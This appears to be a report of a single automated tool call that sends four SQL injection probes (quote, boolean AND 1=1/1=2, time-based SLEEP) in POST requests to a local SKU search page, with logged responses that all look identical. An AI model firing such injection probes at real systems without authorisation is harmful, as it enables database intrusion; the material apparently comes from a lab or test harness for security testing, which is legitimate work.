# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-1
- **Identifier**: sqli_post_packet_mode
- **Call ID**: 3EcdDju7s25AEOIXf8gLxsUV8RK

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
packet: |-
    POST /sku_search.php HTTP/1.1
    Host: 127.0.0.1:8081
    Content-Type: application/x-www-form-urlencoded
    Connection: close

    {{PATH}}
paths: |-
    search=%27
    search=test%27+AND+1%3D1--+
    search=test%27+AND+1%3D2--+
    search=test%27+AND+SLEEP%283%29--+
redirect-times: 3
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 1, Delay: 0.00s, Timeout: 15s
[info] Starting sequential batch requests...
[info] [1/4] search=%27 -> Status: 200, Size: 340 bytes
[info] [2/4] search=test%27+AND+1%3D1--+ -> Status: 200, Size: 340 bytes
[info] [3/4] search=test%27+AND+1%3D2--+ -> Status: 200, Size: 340 bytes
[info] [4/4] search=test%27+AND+SLEEP%283%29--+ -> Status: 200, Size: 340 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4213739449.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #1 ---
Path: search=%27
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:14:33 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #2 ---
Path: search=test%27+AND+1%3D1--+
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:14:33 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #3 ---
Path: search=test%27+AND+1%3D2--+
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:14:33 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #4 ---
Path: search=test%27+AND+SLEEP%283%29--+
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:14:33 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      search=%27                                         200      340       
[info] 2      search=test%27+AND+1%3D1--+                        200      340       
[info] 3      search=test%27+AND+1%3D2--+                        200      340       
[info] 4      search=test%27+AND+SLEEP%283%29--+                 200      340       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
